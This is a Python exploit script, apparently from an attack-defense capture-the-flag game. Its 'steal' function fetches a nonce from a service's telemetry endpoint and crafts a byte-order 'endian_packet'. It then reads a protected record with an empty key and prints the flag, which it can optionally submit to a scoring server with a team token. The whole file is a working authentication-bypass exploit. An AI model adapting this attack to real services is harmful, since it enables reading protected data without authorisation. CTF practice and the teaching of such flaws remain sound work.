#!/usr/bin/env python3
"""Generation 8 path 1: network-order diagnostic bytes unpacked as little endian."""
import json
import os
import sys
import urllib.request

try:
    from .submit import submit
except ImportError:
    from submit import submit


def request(base, path, body=None):
    payload = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=payload,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    packet = [1 + nonce % 2, 0, 0, 0]
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"endian_packet": packet}})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
